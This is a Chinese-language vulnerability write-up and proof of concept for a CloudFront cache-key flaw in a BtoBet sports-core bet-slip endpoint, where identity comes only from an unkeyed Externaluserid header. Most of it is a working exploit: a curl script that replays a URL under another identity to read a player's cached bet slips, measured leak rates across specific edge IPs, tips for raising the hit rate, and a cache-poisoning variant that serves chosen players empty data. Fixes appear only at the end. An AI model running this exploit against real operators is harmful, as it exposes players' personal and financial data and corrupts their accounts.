# BtoBet sports-core /rest/Mobile/GetBetSlipsForUser —— CloudFront 缓存键不含 Externaluserid 身份头

## 0) 原理与前提
- 身份完全由请求头 `Externaluserid: <CID>` 决定；query 里的 `UserID/Page/betSlipGroupStatusID/Culture/cb` 全部参与缓存键。
- 响应头 `cache-control: public, max-age=30` → 可被 CloudFront 公共缓存 30 秒。
- CloudFront 缓存键未包含 `Externaluserid`（unkeyed header）→ 同一 URL 的条目对任意身份共享。
- 前置：匿名；无 Cookie/Token/会话；两次请求需落同一 CloudFront 边缘机、间隔 <30s。
- 同一 POP 内有多台边缘机 → 命中率按边缘分布，约 18%，单边缘最高 3/6。

入口：
```
https://sports-core.<operator-domain>/rest/Mobile/GetBetSlipsForUser?UserID=1&Page=1&betSlipGroupStatusID=2&Culture=en&cb=<固定值>
```

## 1) 复现脚本
```bash
#!/usr/bin/env bash
# 用法：./probe.sh <CID_A> [edge_ip]
CID_A="${1:?真实/任意 CID}" ; IP="${2:-13.249.231.94}"
H='sports-core.<operator-domain>'
U='/rest/Mobile/GetBetSlipsForUser?UserID=1&Page=1&betSlipGroupStatusID=2&Culture=en&cb=4812362859'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

req(){ curl -sk --noproxy '*' --resolve "$H:443:$IP" -D "$2.hdr" -o "$2.body" \
        -H "Externaluserid: $1" -H "User-Agent: $UA" "https://$H$U"; \
       printf '%-10s size=%s md5=%s\n' "$1" "$(wc -c <"$2.body")" "$(md5sum <"$2.body" | cut -c1-16)"; \
       grep -iE '^(age|x-cache|cache-control|x-amz-cf-pop|content-length)' "$2.hdr" | tr -d '\r'; }

req "$CID_A" a            # ① A 身份，缓存进条目
req 999888777 b           # ② 不存在的身份，同 URL —— 命中即拿到 A 的投注单
```

## 2) 实测结果（2026-11-12 18:10–18:20 UTC，ARTEX 执行机 curl 8.18.0）
```
① Externaluserid: 3021313
   HTTP/2 200  content-length: 8376  cache-control: public,max-age=30  x-amz-cf-pop: SIN3-P5
   正文: "UserID":<REDACTED>,"Username":"<REDACTED> (Bronze)","Name":"<REDACTED>",
        "CurrencyCode":"MWK","Stake":100.00,"BetSlipGroupID":<REDACTED> ...
② 同 URL, Externaluserid: 999888777（不存在）
   HTTP/2 200  content-length: 8376  age: 0  x-cache: Miss from cloudfront  x-amz-cf-pop: SIN3-P5
   md5 与 ① 逐字节相同
③ 阴性对照：同身份换新 cb
   HTTP/2 200  86 字节  {"BetSlipGroupsData":null,"CurrencyCode":null,"ResponseMessage":null,"ResponseCode":0}
```

## 3) 判据
1. **成立**：同 URL 仅换 `Externaluserid`，`content-length` 与 body md5 与上一位完全一致，且响应带 `age: N`（条目确实来自边缘缓存）。
2. **归因**：必须做阴性对照 —— 换 `cb`（或追加任意随机 query 参数）后返回 86B null，说明 query 在缓存键内、泄漏来自同 URL 跨身份复用，而不是服务端身份解析错误。
3. **分布性**：换边缘 IP、多轮重试统计命中率；多次命中且分布在多个边缘段 = 分发级缓存键缺陷，不是单点偶发。

缓存键归因实测（各 8 轮）：同 URL 对照 1/8 泄漏；改 cb 0/8；追加随机 query 参数 0/8；改 User-Agent 2/8（无关）；改 Accept-Language 3/8（无关）；改 Accept-Encoding 0/8；加 X-Forwarded-For 0/8。

命中率实测：同 URL 跨身份 132 次命中 24 次（≈18%）；严格并发 1/12；两个真实身份间串号 3/12（B 自身本应为 183B 空列表）；无 cb 的固定 URL 4/12。
多边缘：13.249.231.97 0/6、13.249.231.105 1/6、99.86.18.10 1/6、18.65.0.10 3/6、13.35.190.10 0/6。

## 4) 反向影响（可用性/完整性污染）
先请求固定 URL + `Externaluserid: 999888777`（把 86B null 缓存进去），50ms 后同 URL 用真实身份 `3021313` → 1/12 次真实玩家收到 86B 空投注单列表。即该缺陷同时是「可对指定玩家塞空数据」的缓存污染。

## 5) 常见失败原因
- `cb` 值在两次请求间被改动 → 换了缓存键，永远拿不到别人的数据。
- 两次请求落到不同边缘机（POP 内多台边缘），或间隔超过 30s 条目已过期。
- 本机走系统代理导致出口 POP 漂移，必须 `--noproxy '*'` + `--resolve` 固定边缘 IP。
- 目标 POP 未持有该条目 —— 换 IP（13.x / 99.86.x / 18.65.x / 13.35.x 段）多轮重试。

## 6) 修复要点
- 对该类响应返回 `Cache-Control: no-store` / `private`，或显式把身份维度纳入缓存键。
- CloudFront 上禁止 `public` 缓存带用户身份语义的 REST 响应；对 `/rest/Mobile/*` 走 no-cache 行为。
- 服务端不要用可伪造的裸请求头做身份判定（应走签名/会话校验）。